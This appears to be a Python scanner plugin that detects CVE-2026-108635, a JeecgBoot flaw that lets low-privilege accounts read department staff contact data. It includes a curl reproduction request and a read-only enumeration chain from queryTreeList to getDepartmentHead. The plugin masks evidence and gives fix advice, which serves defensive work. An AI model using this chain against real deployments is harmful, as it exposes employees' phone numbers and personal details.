# -*- coding: utf-8 -*-
"""CVE-2026-108635：JeecgBoot 部门负责人/员工信息越权读取

漏洞
====
JeecgBoot ≤3.9.5 的 `GET /sys/sysDepart/getDepartmentHead` 没有权限注解，
低权账号可枚举 `departId` 读取部门员工列表（姓名、头像、岗位、手机/电话，
包括标记隐藏的联系方式）。部门 id 可从同样免权限的 `/sys/sysDepart/queryTreeList`
获取，形成完整的只读枚举链。

安全边界
========
只发 GET；不修改部门/用户；不输出手机号等字段值，证据只记录条数、脱敏姓名与字段名。
"""

from __future__ import annotations

import json

from common.models import STATUS_CONFIRMED, STATUS_SAFE, STATUS_UNKNOWN, ScanResult, UnknownReason
from core.http import join_url
from core.lowpriv import resolve_surface_account
from lib.colors import no, ok
from lib.jeecg_auth import login_token
from lib.output import emit
from plugins.base import PluginBase

TREE_PATHS = ("/sys/sysDepart/queryTreeList",)
HEAD_PATH = "/sys/sysDepart/getDepartmentHead"
PREFIXES = ("/jeecg-boot", "")
DENIED_HINTS = ("没有权限", "未登录", "请登录", "unauthorized", "forbidden")
CONTACT_KEYS = ("realname", "telephone", "phone", "avatar", "main_dep_post_id", "iz_hide_contact")


def _parse_json(text):
    try:
        return json.loads(text or "")
    except (ValueError, TypeError):
        return None


def _is_denied(resp) -> bool:
    if getattr(resp, "status_code", 0) in (401, 403):
        return True
    body = _parse_json(getattr(resp, "text", ""))
    if isinstance(body, dict) and body.get("code") in (401, 403, 510):
        return True
    text = (getattr(resp, "text", "") or "").lower()
    return any(h in text for h in DENIED_HINTS)


def _body(resp):
    if getattr(resp, "status_code", 0) != 200:
        return None
    body = _parse_json(getattr(resp, "text", ""))
    if not isinstance(body, dict):
        return None
    if body.get("code") not in (0, 200, None):
        return None
    return body


def _depart_id(body) -> str:
    """从 queryTreeList 结果里取第一个部门 id（递归兼容嵌套 children）。"""
    data = body.get("result") if "result" in body else body.get("data")

    def walk(node):
        if isinstance(node, list):
            for item in node:
                found = walk(item)
                if found:
                    return found
        elif isinstance(node, dict):
            if node.get("id") not in (None, "", 0, "0"):
                return str(node["id"])
            for key in ("children", "list"):
                found = walk(node.get(key))
                if found:
                    return found
        return ""

    return walk(data)


def _staff_rows(body):
    data = body.get("result") if "result" in body else body.get("data")
    if isinstance(data, dict):
        for key in ("records", "list", "rows", "items"):
            if isinstance(data.get(key), list):
                data = data[key]
                break
    if not isinstance(data, list):
        return []
    return [x for x in data if isinstance(x, dict)]


def _mask(value: str) -> str:
    value = str(value or "")
    if not value:
        return ""
    return value[:1] + "*" * max(1, len(value) - 1)


class JeecgDepartHeadAuthzPlugin(PluginBase):
    name = "JeecgBoot 部门负责人信息越权"
    cve = "CVE-2026-108635"
    cve_published = "2026-10-10"
    source = "NVD"
    severity = "medium"
    category = "vuln"
    affected_versions = "<=3.9.5"
    cvss_vector = "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N"
    compliance = "等保2.0:8.1.3;OWASP:A01:2021"
    vuln_type = "auth"
    description = (
        "JeecgBoot <=3.9.5 的 /sys/sysDepart/getDepartmentHead 缺少权限校验，"
        "低权账号可枚举部门员工手机号/联系方式（CVE-2026-108635）"
    )
    fix = "升级 JeecgBoot 至 3.9.6+；为 getDepartmentHead 补权限与部门归属校验；隐藏字段脱敏"
    fix_detail = (
        "【升级方案】升级 JeecgBoot 至 3.9.6+（补权限注解）\n"
        "【代码修复】/sys/sysDepart/getDepartmentHead 增加数据权限校验；\n"
        "  对 iz_hide_contact=1 的字段强制脱敏/不返回\n"
        "【最小化】只返回必要字段（姓名/岗位），不返回手机号/电话\n"
        "【合规】OWASP A01:2021 失效的访问控制；等保 2.0 8.1.3"
    )
    reproduce = (
        "# 低权账号读取部门员工（只读）：\n"
        'curl -i "http://target/jeecg-boot/sys/sysDepart/getDepartmentHead?departId=1&pageNo=1&pageSize=10" \\\n'
        '  -H "X-Access-Token: <低权 token>"\n'
        "# 预期（漏洞版）：200 + result.records 含 realname/telephone/phone\n"
        '# 预期（修复版）：200 + {"code":510,"message":"没有权限"} 或 401/403'
    )

    def verify(self, target, session):
        last_url = join_url(target, HEAD_PATH)
        account = resolve_surface_account(session)
        saw_wall = False

        # 1) 未登录：直接探测（部分网关可能放行）
        for prefix in PREFIXES:
            body = self._get_body(session, target, f"{prefix}{HEAD_PATH}", {"departId": "1"})
            if body is not None:
                hit = self._hit(join_url(target, f"{prefix}{HEAD_PATH}"), body)
                if hit:
                    emit(ok("存在 JeecgBoot 部门负责人信息越权（未登录）"))
                    return hit
            resp = self._raw_get(session, target, f"{prefix}{HEAD_PATH}", {"departId": "1"})
            if resp is not None and _is_denied(resp):
                saw_wall = True
                break

        if not saw_wall:
            emit(no("JeecgBoot 部门负责人信息越权（未发现接口）"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence="未发现可识别的 getDepartmentHead 响应（可能已修复/路径不同），无法判定",
                unknown_reason=UnknownReason.ENDPOINT_ABSENT.value,
            )

        if not account:
            emit(no("JeecgBoot 部门负责人信息越权（缺少低权账号）"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence="接口要求登录；未提供 --surface-account 低权账号，无法安全验证",
                unknown_reason=UnknownReason.NO_LOWPRIV.value,
            )

        token, login_url = login_token(session, target, account[0], account[1])
        if not token:
            emit(no("JeecgBoot 部门负责人信息越权（低权登录失败）"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence="低权账号登录失败，无法验证",
                unknown_reason=UnknownReason.AUTH_WALL.value,
            )
        headers = {"X-Access-Token": token}

        # 2) 低权：先取部门 id（只读），再读部门员工
        depart_id = ""
        for prefix in PREFIXES:
            for tree in TREE_PATHS:
                body = self._get_body(session, target, f"{prefix}{tree}", {}, headers)
                if body is not None:
                    depart_id = _depart_id(body)
                    if depart_id:
                        break
            if depart_id:
                break
        if not depart_id:
            depart_id = "1"  # 常见根部门 id；仅按公开 id 探测，不遍历

        denied = 0
        saw_business = False
        for prefix in PREFIXES:
            url = join_url(target, f"{prefix}{HEAD_PATH}")
            resp = self._raw_get(
                session,
                target,
                f"{prefix}{HEAD_PATH}",
                {"departId": depart_id, "pageNo": "1", "pageSize": "10"},
                headers,
            )
            if resp is None:
                continue
            last_url = url
            if _is_denied(resp):
                denied += 1
                continue
            body = _body(resp)
            if body is None:
                continue
            saw_business = True
            hit = self._hit(url, body)
            if hit:
                emit(ok("存在 JeecgBoot 部门负责人信息越权（低权账号）"))
                return hit
        if denied:
            emit(no("不存在 JeecgBoot 部门负责人信息越权"))
            return ScanResult(
                kind="vuln",
                name=self.name,
                status=STATUS_SAFE,
                url=last_url,
                evidence="低权账号访问 getDepartmentHead 被拒绝（401/403 或 code 510）",
            )
        if saw_business:
            return ScanResult(
                kind="vuln",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence=f"低权账号访问部门 {depart_id} 返回业务响应，但未出现员工联系方式字段（可能无数据）",
                unknown_reason=UnknownReason.INSUFFICIENT_EVIDENCE.value,
            )
        return ScanResult(
            kind="vuln",
            name=self.name,
            status=STATUS_UNKNOWN,
            url=last_url,
            evidence="低权账号访问未得到业务响应（网络/网关差异），无法判定",
            unknown_reason=UnknownReason.INSUFFICIENT_EVIDENCE.value,
        )

    @staticmethod
    def _raw_get(session, target, path, params, headers=None):
        try:
            return session.get(join_url(target, path), params=params, headers=headers or None)
        except Exception:
            return None

    @classmethod
    def _get_body(cls, session, target, path, params, headers=None):
        resp = cls._raw_get(session, target, path, params, headers)
        if resp is None or _is_denied(resp):
            return None
        return _body(resp)

    def _hit(self, url: str, body) -> ScanResult | None:
        rows = _staff_rows(body)
        if not rows:
            return None
        leaked = sorted({key for row in rows for key in CONTACT_KEYS if row.get(key) not in (None, "", [], {})})
        if not leaked:
            return None
        names = [_mask(row.get("realname")) for row in rows[:3] if row.get("realname")]
        evidence = f"低权账号读取部门员工 {len(rows)} 条"
        if names:
            evidence += f"（脱敏样例：{'、'.join(names)}）"
        evidence += "；返回字段：" + "、".join(leaked)
        # 不输出手机号/电话值
        return ScanResult(
            kind="vuln",
            name=self.name,
            severity=self.severity,
            status=STATUS_CONFIRMED,
            url=url,
            evidence=evidence,
            fix=self.fix,
            extra={
                "vuln_type": "auth",
                "plugin_name": "jeecg_depart_head_authz",
                "cve": self.cve,
                "count": len(rows),
                "fields": leaked,
            },
        )
